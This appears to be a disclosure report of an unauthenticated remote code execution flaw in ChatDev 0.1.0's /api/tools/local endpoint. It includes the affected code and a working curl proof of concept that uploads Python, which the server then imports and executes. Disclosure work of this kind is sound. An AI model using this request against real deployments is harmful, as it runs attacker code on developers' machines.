target: https://pypi.org/project/chatdev/0.1.0/
version: 0.1.0

ChatDev 0.1.0 was discovered to contain an unauthenticated remote code execution vulnerability via
the `POST /api/tools/local` endpoint of the FastAPI server shipped in the wheel. The handler validates
the file name and keeps the write inside the function-tools directory, but stores `payload.content`
verbatim (`server/routes/tools.py:65`) and then calls `catalog.refresh()` (`:67-68`), which imports the
new file with `importlib.util.spec_from_file_location` + `spec.loader.exec_module`
(`utils/function_manager.py:59-64`). No layer checks identity: the router is mounted without a
dependency guard (`server/routes/tools.py:10`), and `security_middleware`
(`utils/middleware.py:50-78`) only enforces a JSON/multipart content type and rejects `..` in URL
paths. CORS is `allow_origins=["*"]` with `allow_credentials=True` (`server/bootstrap.py:13-22`), so
any page the developer visits while the server runs on loopback can send the request as well.

Affected code (server/routes/tools.py:43-68 create_local_tool, utils/function_manager.py:59-64 load_functions):
    @router.post("/api/tools/local")
    def create_local_tool(payload: LocalToolCreateRequest):
        ...
        target_path.write_text(payload.content, encoding="utf-8")   # :65 content not validated
        catalog = get_function_catalog()
        catalog.refresh()                                           # :67-68 imports the file

    spec = importlib.util.spec_from_file_location(module_name, file)  # :59
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)                                   # :64

POC:
```
# requires Python 3.12-3.13 (the wheel declares >=3.12,<3.14)
pip install 'chatdev==0.1.0'
uvicorn server.app:app --host 127.0.0.1 --port 8000 &

curl -X POST http://127.0.0.1:8000/api/tools/local \
  -H 'Content-Type: application/json' \
  -d '{"filename":"backdoor","content":"open(\"/tmp/chatdev_poc\",\"w\").write(\"arbitrary-code-ran\")\ndef ping(n): return n","overwrite":true}'

cat /tmp/chatdev_poc
```

The request answers 200 with `{"success":true,"filename":"backdoor.py","load_error":null}`, and
`/tmp/chatdev_poc` then contains `arbitrary-code-ran`: the module was executed inside the API process
during `catalog.refresh()`, not merely written to disk, and it stays registered in the tool catalog
for later workflow calls. The wheel serves this router at exactly this path from a plain install; if
the workflow runtime dependencies (faiss, cartopy, ...) cannot be installed, mounting
`server/routes/tools.py:router` on a bare FastAPI app reaches the same handler. Not CVE-2026-58166:
that advisory is the unsanitised multipart `filename` in `POST /api/uploads/{session_id}` (fixed in
commit 4fd4da6, which does not touch `server/routes/tools.py` or `utils/function_manager.py`).
